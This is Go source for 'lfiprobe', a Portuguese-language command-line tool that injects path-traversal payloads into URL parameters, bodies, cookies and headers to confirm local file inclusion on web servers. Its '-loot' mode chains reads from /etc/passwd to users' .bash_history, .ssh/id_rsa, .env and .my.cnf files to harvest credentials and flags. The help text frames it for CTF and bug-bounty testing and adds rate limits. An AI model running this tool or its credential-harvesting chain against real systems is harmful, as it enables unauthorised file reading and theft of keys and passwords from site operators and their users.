package main

import (
	"bufio"
	"context"
	"crypto/tls"
	"encoding/json"
	"flag"
	"fmt"
	"io"
	"net/http"
	"os"
	"os/signal"
	"strings"
	"sync"
	"syscall"
	"time"
)

const (
	toolName     = "lfiprobe"
	agentePadrao = "lfiprobe"
)

type listaFlag []string

func (l *listaFlag) String() string { return strings.Join(*l, ", ") }
func (l *listaFlag) Set(v string) error {
	if v = strings.TrimSpace(v); v != "" {
		*l = append(*l, v)
	}
	return nil
}

type listaCSV []string

func (l *listaCSV) String() string { return strings.Join(*l, ", ") }
func (l *listaCSV) Set(v string) error {
	for _, x := range strings.Split(v, ",") {
		if x = strings.TrimSpace(x); x != "" {
			*l = append(*l, x)
		}
	}
	return nil
}

type opcoes struct {
	url       string
	metodo    string
	corpo     string
	cookie    string
	headers   listaFlag
	injs      listaCSV
	prof      int
	arquivos  listaFlag
	wordlists listaFlag
	threads   int
	rate      float64
	timeout   time.Duration
	listar    bool
	maxCorpo  int64
	loot      bool
}

func uso() {
	fmt.Fprint(os.Stderr, `lfiprobe — prova leitura de arquivo (LFI / path traversal)

Você diz ONDE testar; a ferramenta monta as travessias, manda e só reporta o que
tiver PROVA — o conteúdo do arquivo na resposta. Nada é apagado, escrito ou
executado. Para injeção de COMANDO, use o rceprobe.

USO
  lfiprobe -u <url> -inj <ponto> [opções]

PONTOS DE INJEÇÃO (-inj, repetível; aceita vírgula)
  query:nome     parâmetro da URL          body:nome    campo do corpo (form ou JSON)
  cookie:nome    cookie                    header:Nome  cabeçalho
  path           o caminho da URL          auto         todos os detectados
  -listar        mostra os pontos que esta requisição tem, e sai

OPÇÕES
  -u   URL (com query, se houver)          -m   método (padrão: GET, ou POST com -d)
  -d   corpo                               -H   header "Chave: valor" (repetível)
  -b   cookie ("a=1; b=2")
  -prof  níveis de ../ (padrão 6)          -arquivo  alvo extra de LFI (repetível)
  -w   wordlist de caminhos (repetível; seclists/Fuzzing/LFI tem várias)
  -t   simultâneas (padrão 6)              -timeout  por requisição (padrão 12s)
  -rate  teto de requisições por segundo (0 = sem teto; aceita fração: 0.5)
  -json  NDJSON em stdout (ver ../EVENTOS.md)
  -loot  COLHEITA: depois de confirmar, encadeia a leitura (ver abaixo)

COLHEITA (-loot) — a LFI dirigida pelo que ela mesma já leu
  Confirmar a falha é metade do trabalho; a outra metade é descobrir QUAL arquivo
  ler. Wordlist não sabe o nome do usuário do alvo. O passwd sabe.
    /etc/passwd  →  usuários e homes reais
                 →  <home>/.bash_history, .ssh/id_rsa, .env, .my.cnf, flag.txt ...
                 →  os caminhos que esses arquivos CITAM  →  flag / credencial
  Foi assim que um desafio de CTF de LFI caiu: o histórico do masteruser
  tinha uma linha só — "cat /home/masteruser/flag.txt" — e nenhuma wordlist
  teria adivinhado esse caminho. Só leitura; teto de 400 requisições.

RITMO
  -t limita quantas requisições estão VOANDO; -rate limita quantas SAEM por
  segundo. São perguntas diferentes: com -t 6 contra um alvo rápido saem ~300
  req/s. Em bug bounty, -rate é o que honra o "max N req/s" do escopo.
  429 e 503 freiam a varredura sozinhos, com Retry-After quando o alvo o manda.

EXEMPLOS
  # ver onde dá para injetar nesta requisição
  lfiprobe -u "http://alvo.lab/index.php?page=home&id=2" -listar

  # LFI no parâmetro que parece caminho de arquivo
  lfiprobe -u "http://alvo.lab/index.php?page=home" -inj query:page

  # com as wordlists de caminhos do seclists, a 5 req/s
  lfiprobe -u "http://alvo.lab/index.php?page=home" -inj query:page -rate 5 \
           -w seclists/Fuzzing/LFI/LFI-gracefulsecurity-linux.txt

  # campo de um corpo JSON
  lfiprobe -u http://alvo.lab/api/doc -d '{"file":"a.txt"}' \
           -H "Content-Type: application/json" -inj body:file

  # confirmar E colher: passwd → homes → históricos → o que eles citarem
  lfiprobe -u "http://alvo.lab/img/index.php?id=1.png" -inj query:id -loot
`)
}

func parse(args []string) opcoes {
	var o opcoes
	fs := flag.NewFlagSet(toolName, flag.ContinueOnError)
	fs.SetOutput(io.Discard)
	fs.Usage = uso
	fs.StringVar(&o.url, "u", "", "")
	fs.StringVar(&o.metodo, "m", "", "")
	fs.StringVar(&o.corpo, "d", "", "")
	fs.StringVar(&o.cookie, "b", "", "")
	fs.Var(&o.headers, "H", "")
	fs.Var(&o.injs, "inj", "")
	fs.IntVar(&o.prof, "prof", 6, "")
	fs.Var(&o.arquivos, "arquivo", "")
	fs.Var(&o.wordlists, "w", "")
	fs.IntVar(&o.threads, "t", 6, "")
	fs.Float64Var(&o.rate, "rate", 0, "")
	fs.DurationVar(&o.timeout, "timeout", 12*time.Second, "")
	fs.BoolVar(&o.listar, "listar", false, "")
	fs.BoolVar(&jsonOut, "json", false, "")
	fs.BoolVar(&o.loot, "loot", false, "")
	fs.Int64Var(&o.maxCorpo, "maxcorpo", 512*1024, "")

	if err := fs.Parse(args); err != nil {
		uso()
		fmt.Fprintf(os.Stderr, "\n%s: %v\n", toolName, err)
		os.Exit(2)
	}
	if o.url == "" {
		uso()
		fmt.Fprintf(os.Stderr, "\n%s: falta -u\n", toolName)
		os.Exit(2)
	}
	if o.rate < 0 {
		uso()
		fmt.Fprintf(os.Stderr, "\n%s: -rate não pode ser negativo\n", toolName)
		os.Exit(2)
	}
	if o.threads < 1 {
		o.threads = 1
	}
	if o.prof < 1 {
		o.prof = 1
	}
	return o
}

func diga(format string, a ...any) {
	if jsonOut {
		return
	}
	fmt.Printf(format+"\n", a...)
}

type resultado struct {
	Ponto  ponto
	Pay    payload
	Ver    veredito
	Status int
	Ms     int64

	Candidata bool
}

func main() {
	o := parse(os.Args[1:])
	inicio := time.Now()
	if jsonOut {
		jsonW = bufio.NewWriter(os.Stdout)
		jsonEnc = json.NewEncoder(jsonW)
	}
	emit("begin", evt{"v": 1, "argv": os.Args[1:], "start": inicio.UTC().Format(time.RFC3339)})

	req, err := novoPedido(o.url, o.metodo, o.corpo, o.headers, o.cookie)
	if err != nil {
		die(inicio, err)
	}

	if o.listar {
		ps := req.Descobrir()
		diga("%s %s", req.Metodo, req.URL)
		if len(ps) == 0 {
			diga("nenhum ponto: a URL não tem query e o corpo está vazio")
		}
		for _, p := range ps {
			diga("  %-16s valor atual: %s", p.String(), cortar(p.Valor, 60))
			emit("ponto", evt{"tipo": p.Tipo, "nome": p.Nome, "valor": p.Valor})
		}
		fim(inicio, true, "", nil)
		return
	}

	pontos, err := req.Resolver(o.injs)
	if err != nil {
		die(inicio, err)
	}

	payloads := payloadsLFI(o.prof, o.arquivos)
	if len(o.wordlists) > 0 {
		entradas, err := lerWordlists(o.wordlists)
		if err != nil {
			die(inicio, err)
		}
		payloads = append(payloads, payloadsDeWordlist(entradas, o.prof)...)
	}

	cliente := &http.Client{
		Timeout:       o.timeout,
		Transport:     &http.Transport{Proxy: http.ProxyFromEnvironment, TLSClientConfig: &tls.Config{InsecureSkipVerify: true}},
		CheckRedirect: func(*http.Request, []*http.Request) error { return http.ErrUseLastResponse },
	}
	ctx, cancelar := signal.NotifyContext(context.Background(), os.Interrupt, syscall.SIGTERM)
	defer cancelar()

	lim := novoLimitador(o.rate)

	total := len(pontos) * len(payloads)
	fmt.Fprintf(os.Stderr, "%s: %d ponto(s) × %d payload(s) = %d requisição(ões)%s\n",
		toolName, len(pontos), len(payloads), total, tetoEmTexto(o.rate, total))
	for _, p := range pontos {
		fmt.Fprintf(os.Stderr, "  ponto: %s\n", p.String())
	}

	bases := map[string]oraculo{}
	for _, pt := range pontos {
		bases[pt.String()] = medirBase(ctx, cliente, req, pt, o.maxCorpo, lim)
	}

	tipo := make(chan resultado, 16)
	var wg sync.WaitGroup
	vagas := make(chan struct{}, o.threads)
	var feitos int64
	var mu sync.Mutex

	go func() {
		for _, pt := range pontos {
			for _, pay := range payloads {
				if ctx.Err() != nil {
					break
				}
				wg.Add(1)
				vagas <- struct{}{}
				go func(pt ponto, pay payload) {
					defer wg.Done()
					defer func() { <-vagas }()
					r, ok := tentar(ctx, cliente, req, pt, pay, o.maxCorpo, bases[pt.String()], lim)
					mu.Lock()
					feitos++
					n := feitos
					mu.Unlock()
					if n%25 == 0 {
						fmt.Fprintf(os.Stderr, "Progress: [%d/%d]\n", n, total)
					}
					if ok {
						tipo <- r
					}
				}(pt, pay)
			}
		}
		wg.Wait()
		close(tipo)
	}()

	confirmados := map[string]resultado{}
	for r := range tipo {
		chave := r.Ponto.String()
		if r.Candidata {
			chave += "|candidata"
		}
		if _, ja := confirmados[chave]; ja {
			continue
		}
		confirmados[chave] = r
		reportar(r, o)
	}

	if o.loot && ctx.Err() == nil {
		if r, ok := melhorParaColheita(confirmados); ok {
			base := bases[r.Ponto.String()]
			if !base.Valido {
				base = medirBase(ctx, cliente, req, r.Ponto, o.maxCorpo, lim)
			}
			colher(&colheita{
				ctx: ctx, cli: cliente, req: req, pt: r.Ponto,
				prefixo: r.Pay.Prefixo, filtro: r.Pay.Filtro, base: base,
				max: o.maxCorpo, lim: lim, threads: o.threads,
				lidos: map[string]string{},
			})
		} else {
			diga("")
			diga("-loot pedido, mas não há travessia CONFIRMADA para encadear (candidata não serve).")
		}
	}

	freadas, intervalo := lim.resumo()
	if len(confirmados) == 0 {
		diga("nada confirmado: nenhuma travessia produziu prova de leitura.")
		diga("Isso NÃO quer dizer que o parâmetro é seguro — quer dizer que estas variações não passaram.")
		if freadas > 0 {
			diga("Atenção: o alvo devolveu %d resposta(s) 429/503. Parte da varredura correu sob "+
				"rate limit, e resposta freada não vale como \"não vulnerável\".", freadas)
		}
	}
	extra := evt{}
	if freadas > 0 {
		extra["rate_limited"] = freadas
		extra["intervalo_final_ms"] = intervalo.Milliseconds()
	}
	fim(inicio, ctx.Err() == nil,
		map[bool]string{true: "", false: "interrompido por sinal"}[ctx.Err() == nil], extra)
}

func tetoEmTexto(rate float64, total int) string {
	if rate <= 0 {
		return ""
	}
	d := time.Duration(float64(total) / rate * float64(time.Second))
	return fmt.Sprintf(", a no máximo %g req/s (~%s)", rate, d.Round(time.Second))
}

func medirBase(ctx context.Context, c *http.Client, p *pedido, pt ponto, max int64, lim *limitador) oraculo {
	valor := "/nao-existe-" + marcadorNovo() + "/x"
	r, err := p.Montar(pt, valor)
	if err != nil {
		return oraculo{}
	}
	if lim.esperar(ctx) != nil {
		return oraculo{}
	}
	resp, err := c.Do(r.WithContext(ctx))
	if err != nil {
		return oraculo{}
	}
	defer resp.Body.Close()
	lim.observar(resp)
	b, _ := io.ReadAll(io.LimitReader(resp.Body, max))
	return oraculo{Status: resp.StatusCode, Tamanho: len(b),
		Amostra: primeirasLinhas(string(b), 3), Corpo: string(b), Valido: true}
}

func tentar(ctx context.Context, c *http.Client, p *pedido, pt ponto, pay payload, max int64, base oraculo, lim *limitador) (resultado, bool) {
	r, err := p.Montar(pt, pay.Valor)
	if err != nil {
		return resultado{}, false
	}
	if lim.esperar(ctx) != nil {
		return resultado{}, false
	}
	r = r.WithContext(ctx)
	t0 := time.Now()
	resp, err := c.Do(r)
	if err != nil {
		return resultado{}, false
	}
	defer resp.Body.Close()
	lim.observar(resp)
	b, _ := io.ReadAll(io.LimitReader(resp.Body, max))
	corpo := string(b)
	ms := time.Since(t0).Milliseconds()

	if ver := avaliar(pay, corpo); ver.Confirmado {
		// Baseline: se a mesma assinatura já aparece na resposta de controle
		// (caminho inexistente), ela faz parte da página — não é prova de leitura.
		if pay.Prova == "" || !base.Valido {
			return resultado{Ponto: pt, Pay: pay, Ver: ver, Status: resp.StatusCode, Ms: ms}, true
		}
		if _, naBase := bateProva(pay.Prova, base.Corpo); !naBase {
			return resultado{Ponto: pt, Pay: pay, Ver: ver, Status: resp.StatusCode, Ms: ms}, true
		}
	}
	if pay.DaLista && pay.Prova == "" {
		if dif, porque := base.difere(resp.StatusCode, len(b), corpo); dif {
			return resultado{
				Ponto: pt, Pay: pay, Status: resp.StatusCode, Ms: ms, Candidata: true,
				Ver: veredito{Confirmado: true, Evidencia: porque,
					Extra: primeirasLinhas(corpo, 6)},
			}, true
		}
	}
	return resultado{}, false
}

func reportar(r resultado, o opcoes) {
	if r.Candidata {
		diga("LFI CANDIDATA em %s (destoou da base — não é prova de leitura)", r.Ponto.String())
	} else {
		diga("LFI CONFIRMADO em %s", r.Ponto.String())
	}
	diga("  payload : %s", r.Pay.Valor)
	diga("  como    : %s", r.Pay.Nome)
	diga("  prova   : %s", cortar(r.Ver.Evidencia, 200))
	if r.Ver.Extra != "" {
		diga("  conteúdo:\n%s", indentar(r.Ver.Extra))
	}
	cmd := comandoDeRepro(o, r)
	diga("  repetir : %s\n", cmd)

	if r.Candidata {
		emit("finding", evt{
			"ftype": "lfi-candidata", "sev": "med",
			"title": "LFI candidata em " + r.Ponto.String(),
			"detail": fmt.Sprintf("%s — payload %q; a resposta destoa da base: %s. "+
				"Não é prova de leitura: confira à mão o que voltou.",
				r.Pay.Nome, r.Pay.Valor, r.Ver.Evidencia),
			"url": o.url, "cmds": []string{cmd},
		})
		return
	}
	emit("finding", evt{
		"ftype": "lfi-confirmada",
		"sev":   "high",
		"title": "LFI em " + r.Ponto.String(),
		"detail": fmt.Sprintf("%s — payload %q; prova: %s", r.Pay.Nome, r.Pay.Valor,
			cortar(r.Ver.Evidencia, 300)),
		"url":  o.url,
		"cmds": []string{cmd},
	})
	if r.Ver.Extra != "" {
		emit("loot", evt{
			"key":     "lfi:" + r.Ponto.String(),
			"preview": r.Ver.Extra,
			"bytes":   len(r.Ver.Extra),
		})
	}
}

func comandoDeRepro(o opcoes, r resultado) string {
	var b strings.Builder
	b.WriteString(toolName + " -u " + citar(o.url))
	if o.metodo != "" {
		b.WriteString(" -m " + o.metodo)
	}
	if o.corpo != "" {
		b.WriteString(" -d " + citar(o.corpo))
	}
	for _, h := range o.headers {
		b.WriteString(" -H " + citar(h))
	}
	if o.cookie != "" {
		b.WriteString(" -b " + citar(o.cookie))
	}
	b.WriteString(" -inj " + citar(r.Ponto.String()))
	if o.rate > 0 {
		b.WriteString(fmt.Sprintf(" -rate %g", o.rate))
	}
	return b.String()
}

func citar(s string) string {
	if s == "" || strings.ContainsAny(s, " \t'\"|;&$`()<>*?[]{}") {
		return "'" + strings.ReplaceAll(s, "'", `'\''`) + "'"
	}
	return s
}

func cortar(s string, n int) string {
	s = strings.TrimSpace(strings.ReplaceAll(s, "\n", " "))
	if len(s) <= n {
		return s
	}
	return s[:n] + "…"
}

func indentar(s string) string {
	var b strings.Builder
	for _, l := range strings.Split(s, "\n") {
		b.WriteString("    " + l + "\n")
	}
	return strings.TrimRight(b.String(), "\n")
}

func die(inicio time.Time, err error) {
	fmt.Fprintf(os.Stderr, "%s: %v\n", toolName, err)
	fim(inicio, false, err.Error(), nil)
	os.Exit(1)
}

func fim(inicio time.Time, ok bool, errMsg string, extra evt) {
	e := evt{"ok": ok, "count": jsonCount(), "dur_ms": time.Since(inicio).Milliseconds()}
	for k, v := range extra {
		e[k] = v
	}
	if errMsg != "" {
		e["err"] = errMsg
	}
	emit("end", e)
	if jsonW != nil {
		jsonW.Flush()
	}
}
